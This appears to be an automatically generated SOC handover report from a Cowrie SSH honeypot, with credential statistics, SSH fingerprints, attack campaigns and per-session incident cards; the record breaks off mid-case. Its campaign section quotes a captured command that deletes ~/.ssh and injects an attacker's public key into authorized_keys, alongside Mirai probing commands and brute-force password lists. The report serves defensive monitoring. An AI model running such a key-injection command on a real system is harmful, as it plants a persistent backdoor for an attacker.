# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-27 |
| **Generated At** | 2026-12-27T17:42:10Z |
| **Shift Time** | 17:42 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **455** |
| Confirmed Threats | **420** |
| False Positives Filtered | **35** (7.7%) |
| Unique Attacker IPs | **291** |
| Countries of Origin | **38** |
| High Severity Cases | **297** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **158** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **2258** |
| Unique Credential Pairs | **2054** |
| Unique Usernames | **618** |
| Unique Passwords | **1469** |
| Successful Auth Pairs | **2173** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 719 |
| `admin` | 98 |
| `ubuntu` | 61 |
| `user` | 38 |
| `test` | 35 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 133 |
| `123` | 71 |
| `1234` | 48 |
| `` | 34 |
| `12345678` | 33 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `root` | `` | 23 |
| `admin` | `vivo12345` | 18 |
| `test` | `test` | 13 |
| `admin` | `Admin@1234` | 12 |
| `admin` | `admin` | 11 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `ubuntu` | `1` | `193.47.62.147` | 2026-12-27T02:56:31 |
| `linaro` | `123` | `171.25.158.70` | 2026-12-27T02:57:36 |
| `linaro` | `t7GgO0xo4uzg` | `171.25.158.70` | 2026-12-27T02:57:37 |
| `azureuser` | `azureuser123` | `10.0.0.73` | 2026-12-27T02:57:42 |
| `azureuser` | `UIWFRy0jiDY5` | `10.0.0.73` | 2026-12-27T02:57:44 |
| `ubuntu` | `123` | `193.47.62.147` | 2026-12-27T02:58:57 |
| `stp` | `stp` | `42.51.32.228` | 2026-12-27T02:59:38 |
| `user` | `user` | `193.47.62.147` | 2026-12-27T03:01:24 |
| `mark` | `mark123` | `103.26.136.52` | 2026-12-27T03:01:37 |
| `mark` | `f0zIlXZx7TTn` | `103.26.136.52` | 2026-12-27T03:01:39 |
| `xmr` | `password` | `10.0.0.73` | 2026-12-27T03:02:12 |
| `promo` | `123456` | `10.0.0.73` | 2026-12-27T03:02:13 |
| `xmr` | `MfYJCLgTaIJU` | `10.0.0.73` | 2026-12-27T03:02:14 |
| `345gs5662d34` | `345gs5662d34` | `10.0.0.73` | 2026-12-27T03:02:18 |
| `promo` | `3245gs5662d34` | `10.0.0.73` | 2026-12-27T03:02:20 |
| `tester` | `123` | `10.0.0.73` | 2026-12-27T03:03:09 |
| `tester` | `L1s9eOg6Ei6f` | `10.0.0.73` | 2026-12-27T03:03:10 |
| `drcomadmin` | `drcomadmin` | `10.0.0.73` | 2026-12-27T03:03:13 |
| `drcomadmin` | `RtjfJ93aFiW9` | `10.0.0.73` | 2026-12-27T03:03:13 |
| `user` | `123456` | `193.47.62.147` | 2026-12-27T03:03:49 |
_… 2153 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **455** |
| Sessions with Fingerprint | **20** |
| Unique HASSH Fingerprints | **20** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| OpenSSH | 160 |
| Go SSH scanner | 149 |
| Unknown | 6 |
| libssh | 3 |
| Paramiko (Python) | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `f02b0c462905...` | libssh-based | 151 | 145 |
| `2ec37a7cc8da...` | Mirai/variant | 103 | 5 |
| `7d01d047ace6...` | Mirai/variant | 14 | 3 |
| `f1e5e9d24e5e...` | Mirai/variant | 7 | 1 |
| `16443846184e...` | Generic scanner | 6 | 5 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `f02b0c462905...` | OpenSSH | 151 | 145 | libssh-based |
| `2ec37a7cc8da...` | Go SSH scanner | 103 | 5 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 14 | 3 | Mirai/variant |
| `95420f9d932d...` | OpenSSH | 8 | 8 | — |
| `f1e5e9d24e5e...` | Go SSH scanner | 7 | 1 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 6 | 5 | Generic scanner |
| `98f63c4d9c87...` | Go SSH scanner | 5 | 5 | Generic scanner |
| `084386fa7ae5...` | Go SSH scanner | 4 | 3 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **109** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 6 | 3 | `T1082, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox TEST
```
```
cat /proc
```
```
./
```
Source IPs: `92.118.39.14`, `92.118.39.10`, `80.94.92.69`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `47.238.77.84`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **291** |
| Unique ASNs | **109** |
| High-Risk ASNs | **88** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 48 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 40 | HIGH |
| `AS14061` | DigitalOcean, LLC | 20 | HIGH |
| `AS398324` | Censys, Inc. | 12 | HIGH |
| `AS37963` | Hangzhou Alibaba Advertising Co.,Ltd. | 11 | HIGH |
| `AS45090` | Shenzhen Tencent Computer Systems Company Limited | 10 | HIGH |
| `AS63949` | Akamai Connected Cloud | 7 | HIGH |
| `AS396982` | Google LLC | 6 | LOW |

---

---

## 🚨 Priority Cases — Immediate Attention (297)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-de7086f1d33e

| Field | Detail |
|---|---|
| **Source IP** | `193.47.62[.]147` |
| **First Seen** | 2026-12-27 02:56 |
| **Last Seen** | 2026-12-27 02:56 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 02:56:29` | `cowrie.session.connect` |
| `2026-12-27 02:56:30` | `cowrie.client.version` |
| `2026-12-27 02:56:30` | `cowrie.client.kex` |
| `2026-12-27 02:56:31` | `cowrie.login.success` |
| `2026-12-27 02:56:32` | `cowrie.session.params` |
| `2026-12-27 02:56:32` | `cowrie.command.input` |
| `2026-12-27 02:56:32` | `cowrie.log.closed` |
| `2026-12-27 02:56:32` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.47.62[.]147` to AbuseIPDB if not already reported
- [ ] Block `193.47.62[.]147` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bba85c546b9e

| Field | Detail |
|---|---|
| **Source IP** | `171.25.158[.]70` |
| **First Seen** | 2026-12-27 02:57 |
| **Last Seen** | 2026-12-27 02:57 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 02:57:35` | `cowrie.session.connect` |
| `2026-12-27 02:57:35` | `cowrie.client.version` |
| `2026-12-27 02:57:35` | `cowrie.client.kex` |
| `2026-12-27 02:57:36` | `cowrie.login.success` |
| `2026-12-27 02:57:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `171.25.158[.]70` to AbuseIPDB if not already reported
- [ ] Block `171.25.158[.]70` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8ffbac0d5aa7

| Field | Detail |
|---|---|
| **Source IP** | `42.51.32[.]228` |
| **First Seen** | 2026-12-27 02:59 |
| **Last Seen** | 2026-12-27 03:04 |
| **Session Duration** | 302s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 02:59:35` | `cowrie.session.connect` |
| `2026-12-27 02:59:35` | `cowrie.client.version` |
| `2026-12-27 02:59:36` | `cowrie.client.kex` |
| `2026-12-27 02:59:38` | `cowrie.login.success` |
| `2026-12-27 03:04:38` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `42.51.32[.]228` to AbuseIPDB if not already reported
- [ ] Block `42.51.32[.]228` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d6a3ea859e31

| Field | Detail |
|---|---|
| **Source IP** | `103.26.136[.]52` |
| **First Seen** | 2026-12-27 03:01 |
| **Last Seen** | 2026-12-27 03:01 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:01:36` | `cowrie.session.connect` |
| `2026-12-27 03:01:36` | `cowrie.client.version` |
| `2026-12-27 03:01:36` | `cowrie.client.kex` |
| `2026-12-27 03:01:37` | `cowrie.login.success` |
| `2026-12-27 03:01:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.26.136[.]52` to AbuseIPDB if not already reported
- [ ] Block `103.26.136[.]52` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a8082179829f

| Field | Detail |
|---|---|
| **Source IP** | `8.219.88[.]133` |
| **First Seen** | 2026-12-27 03:05 |
| **Last Seen** | 2026-12-27 03:05 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:05:52` | `cowrie.session.connect` |
| `2026-12-27 03:05:52` | `cowrie.client.version` |
| `2026-12-27 03:05:52` | `cowrie.client.kex` |
| `2026-12-27 03:05:54` | `cowrie.login.success` |
| `2026-12-27 03:05:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.219.88[.]133` to AbuseIPDB if not already reported
- [ ] Block `8.219.88[.]133` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ed10a4f05fd7

| Field | Detail |
|---|---|
| **Source IP** | `35.210.65[.]152` |
| **First Seen** | 2026-12-27 03:06 |
| **Last Seen** | 2026-12-27 03:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:06:59` | `cowrie.session.connect` |
| `2026-12-27 03:06:59` | `cowrie.login.success` |
| `2026-12-27 03:07:00` | `cowrie.session.params` |
| `2026-12-27 03:07:00` | `cowrie.command.input` |
| `2026-12-27 03:07:00` | `cowrie.command.failed` |
| `2026-12-27 03:07:00` | `cowrie.command.input` |
| `2026-12-27 03:07:00` | `cowrie.command.failed` |
| `2026-12-27 03:07:00` | `cowrie.command.input` |
| `2026-12-27 03:07:00` | `cowrie.log.closed` |
| `2026-12-27 03:07:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.65[.]152` to AbuseIPDB if not already reported
- [ ] Block `35.210.65[.]152` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0dbb7ead0c73

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]14` |
| **First Seen** | 2026-12-27 03:08 |
| **Last Seen** | 2026-12-27 03:08 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo SHELL_TEST, /bin/busybox TEST, cat /proc, ./` |
| **TTPs (MITRE)** | T1078 · T1083 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:08:25` | `cowrie.session.connect` |
| `2026-12-27 03:08:25` | `cowrie.login.success` |
| `2026-12-27 03:08:26` | `cowrie.session.params` |
| `2026-12-27 03:08:26` | `cowrie.command.input` |
| `2026-12-27 03:08:27` | `cowrie.command.input` |
| `2026-12-27 03:08:27` | `cowrie.command.input` |
| `2026-12-27 03:08:28` | `cowrie.command.input` |
| `2026-12-27 03:08:28` | `cowrie.command.failed` |
| `2026-12-27 03:08:29` | `cowrie.log.closed` |
| `2026-12-27 03:08:29` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]14` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]14` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2b2edaabfeea

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]204` |
| **First Seen** | 2026-12-27 03:08 |
| **Last Seen** | 2026-12-27 03:09 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:08:40` | `cowrie.session.connect` |
| `2026-12-27 03:08:40` | `cowrie.telnet.option` |
| `2026-12-27 03:08:40` | `cowrie.telnet.option` |
| `2026-12-27 03:09:12` | `cowrie.login.success` |
| `2026-12-27 03:09:12` | `cowrie.session.params` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]204` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]204` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a99efb37c6cb

| Field | Detail |
|---|---|
| **Source IP** | `8.222.150[.]25` |
| **First Seen** | 2026-12-27 03:15 |
| **Last Seen** | 2026-12-27 03:15 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:15:13` | `cowrie.session.connect` |
| `2026-12-27 03:15:13` | `cowrie.client.version` |
| `2026-12-27 03:15:13` | `cowrie.client.kex` |
| `2026-12-27 03:15:14` | `cowrie.login.success` |
| `2026-12-27 03:15:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.222.150[.]25` to AbuseIPDB if not already reported
- [ ] Block `8.222.150[.]25` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5217b9c66a66

| Field | Detail |
|---|---|
| **Source IP** | `47.102.195[.]163` |
| **First Seen** | 2026-12-27 03:17 |
| **Last Seen** | 2026-12-27 03:17 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:17:04` | `cowrie.session.connect` |
| `2026-12-27 03:17:04` | `cowrie.client.version` |
| `2026-12-27 03:17:04` | `cowrie.client.kex` |
| `2026-12-27 03:17:05` | `cowrie.login.success` |
| `2026-12-27 03:17:07` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.102.195[.]163` to AbuseIPDB if not already reported
- [ ] Block `47.102.195[.]163` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2d3e03fb7855

| Field | Detail |
|---|---|
| **Source IP** | `62.171.159[.]235` |
| **First Seen** | 2026-12-27 03:20 |
| **Last Seen** | 2026-12-27 03:20 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:20:04` | `cowrie.session.connect` |
| `2026-12-27 03:20:04` | `cowrie.client.version` |
| `2026-12-27 03:20:04` | `cowrie.client.kex` |
| `2026-12-27 03:20:05` | `cowrie.login.success` |
| `2026-12-27 03:20:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `62.171.159[.]235` to AbuseIPDB if not already reported
- [ ] Block `62.171.159[.]235` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ed3609a9c876

| Field | Detail |
|---|---|
| **Source IP** | `146.190.74[.]52` |
| **First Seen** | 2026-12-27 03:20 |
| **Last Seen** | 2026-12-27 03:20 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:20:10` | `cowrie.session.connect` |
| `2026-12-27 03:20:10` | `cowrie.client.version` |
| `2026-12-27 03:20:10` | `cowrie.client.kex` |
| `2026-12-27 03:20:11` | `cowrie.login.success` |
| `2026-12-27 03:20:11` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `146.190.74[.]52` to AbuseIPDB if not already reported
- [ ] Block `146.190.74[.]52` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7f3261f7d9ec

| Field | Detail |
|---|---|
| **Source IP** | `8.208.13[.]106` |
| **First Seen** | 2026-12-27 03:22 |
| **Last Seen** | 2026-12-27 03:22 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:22:07` | `cowrie.session.connect` |
| `2026-12-27 03:22:07` | `cowrie.client.version` |
| `2026-12-27 03:22:07` | `cowrie.client.kex` |
| `2026-12-27 03:22:07` | `cowrie.login.success` |
| `2026-12-27 03:22:08` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `8.208.13[.]106` to AbuseIPDB if not already reported
- [ ] Block `8.208.13[.]106` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e9d403a22887

| Field | Detail |
|---|---|
| **Source IP** | `124.222.37[.]57` |
| **First Seen** | 2026-12-27 03:31 |
| **Last Seen** | 2026-12-27 03:31 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:31:18` | `cowrie.session.connect` |
| `2026-12-27 03:31:18` | `cowrie.client.version` |
| `2026-12-27 03:31:18` | `cowrie.client.kex` |
| `2026-12-27 03:31:19` | `cowrie.login.success` |
| `2026-12-27 03:31:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `124.222.37[.]57` to AbuseIPDB if not already reported
- [ ] Block `124.222.37[.]57` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d752a6670ac1

| Field | Detail |
|---|---|
| **Source IP** | `119.91.109[.]207` |
| **First Seen** | 2026-12-27 03:31 |
| **Last Seen** | 2026-12-27 03:31 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:31:19` | `cowrie.session.connect` |
| `2026-12-27 03:31:19` | `cowrie.client.version` |
| `2026-12-27 03:31:19` | `cowrie.client.kex` |
| `2026-12-27 03:31:20` | `cowrie.login.success` |
| `2026-12-27 03:31:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `119.91.109[.]207` to AbuseIPDB if not already reported
- [ ] Block `119.91.109[.]207` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c1305af62c16

| Field | Detail |
|---|---|
| **Source IP** | `123.57.50[.]44` |
| **First Seen** | 2026-12-27 03:46 |
| **Last Seen** | 2026-12-27 03:46 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:46:45` | `cowrie.session.connect` |
| `2026-12-27 03:46:45` | `cowrie.client.version` |
| `2026-12-27 03:46:45` | `cowrie.client.kex` |
| `2026-12-27 03:46:46` | `cowrie.login.success` |
| `2026-12-27 03:46:46` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `123.57.50[.]44` to AbuseIPDB if not already reported
- [ ] Block `123.57.50[.]44` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cf7b7ac60223

| Field | Detail |
|---|---|
| **Source IP** | `35.210.113[.]154` |
| **First Seen** | 2026-12-27 03:50 |
| **Last Seen** | 2026-12-27 03:50 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:50:38` | `cowrie.session.connect` |
| `2026-12-27 03:50:38` | `cowrie.client.version` |
| `2026-12-27 03:50:38` | `cowrie.client.kex` |
| `2026-12-27 03:50:40` | `cowrie.login.success` |
| `2026-12-27 03:50:40` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.113[.]154` to AbuseIPDB if not already reported
- [ ] Block `35.210.113[.]154` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f95577426181

| Field | Detail |
|---|---|
| **Source IP** | `43.110.59[.]99` |
| **First Seen** | 2026-12-27 03:56 |
| **Last Seen** | 2026-12-27 03:56 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:56:05` | `cowrie.session.connect` |
| `2026-12-27 03:56:05` | `cowrie.client.version` |
| `2026-12-27 03:56:05` | `cowrie.client.kex` |
| `2026-12-27 03:56:05` | `cowrie.login.success` |
| `2026-12-27 03:56:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.110.59[.]99` to AbuseIPDB if not already reported
- [ ] Block `43.110.59[.]99` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b6c7f6d9af09

| Field | Detail |
|---|---|
| **Source IP** | `49.51.182[.]144` |
| **First Seen** | 2026-12-27 03:59 |
| **Last Seen** | 2026-12-27 03:59 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 03:59:39` | `cowrie.session.connect` |
| `2026-12-27 03:59:45` | `cowrie.login.success` |
| `2026-12-27 03:59:45` | `cowrie.session.params` |
| `2026-12-27 03:59:50` | `cowrie.log.closed` |
| `2026-12-27 03:59:50` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `49.51.182[.]144` to AbuseIPDB if not already reported
- [ ] Block `49.51.182[.]144` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-277dde34c047

| Field | Detail |
|---|---|
| **Source IP** | `49.51.182[.]144` |
| **First Seen** | 2026-12-27 04:00 |
| **Last Seen** | 2026-12-27 04:00 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:00:00` | `cowrie.session.connect` |
| `2026-12-27 04:00:00` | `cowrie.login.success` |
| `2026-12-27 04:00:01` | `cowrie.session.params` |
| `2026-12-27 04:00:05` | `cowrie.log.closed` |
| `2026-12-27 04:00:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `49.51.182[.]144` to AbuseIPDB if not already reported
- [ ] Block `49.51.182[.]144` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d99d092599ac

| Field | Detail |
|---|---|
| **Source IP** | `193.47.62[.]147` |
| **First Seen** | 2026-12-27 04:01 |
| **Last Seen** | 2026-12-27 04:01 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/bin/./uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:01:10` | `cowrie.session.connect` |
| `2026-12-27 04:01:10` | `cowrie.client.version` |
| `2026-12-27 04:01:10` | `cowrie.client.kex` |
| `2026-12-27 04:01:12` | `cowrie.login.success` |
| `2026-12-27 04:01:13` | `cowrie.session.params` |
| `2026-12-27 04:01:13` | `cowrie.command.input` |
| `2026-12-27 04:01:13` | `cowrie.log.closed` |
| `2026-12-27 04:01:13` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `193.47.62[.]147` to AbuseIPDB if not already reported
- [ ] Block `193.47.62[.]147` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-382d70a71e84

| Field | Detail |
|---|---|
| **Source IP** | `47.82.149[.]62` |
| **First Seen** | 2026-12-27 04:03 |
| **Last Seen** | 2026-12-27 04:04 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:03:59` | `cowrie.session.connect` |
| `2026-12-27 04:03:59` | `cowrie.client.version` |
| `2026-12-27 04:03:59` | `cowrie.client.kex` |
| `2026-12-27 04:04:00` | `cowrie.login.success` |
| `2026-12-27 04:04:02` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `47.82.149[.]62` to AbuseIPDB if not already reported
- [ ] Block `47.82.149[.]62` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-244075286068

| Field | Detail |
|---|---|
| **Source IP** | `36.213.140[.]70` |
| **First Seen** | 2026-12-27 04:33 |
| **Last Seen** | 2026-12-27 04:38 |
| **Session Duration** | 302s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-27 04:33:46` | `cowrie.session.connect` |
| `2026-12-27 04:33:46` | `cowrie.client.version` |
| `2026-12-27 04:33:46` | `cowrie.client.kex` |
| `2026-12-27 04:33:48` | `cowrie.login.success` |
| `2026-12-27 04:38:48` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `36.213.140[.]70` to AbuseIPDB if not already reported
- [ ] Block `36.213.140[.]70` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8b68858c6351

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]14` |
| **First Seen** | 2026-12-27 04:39 |
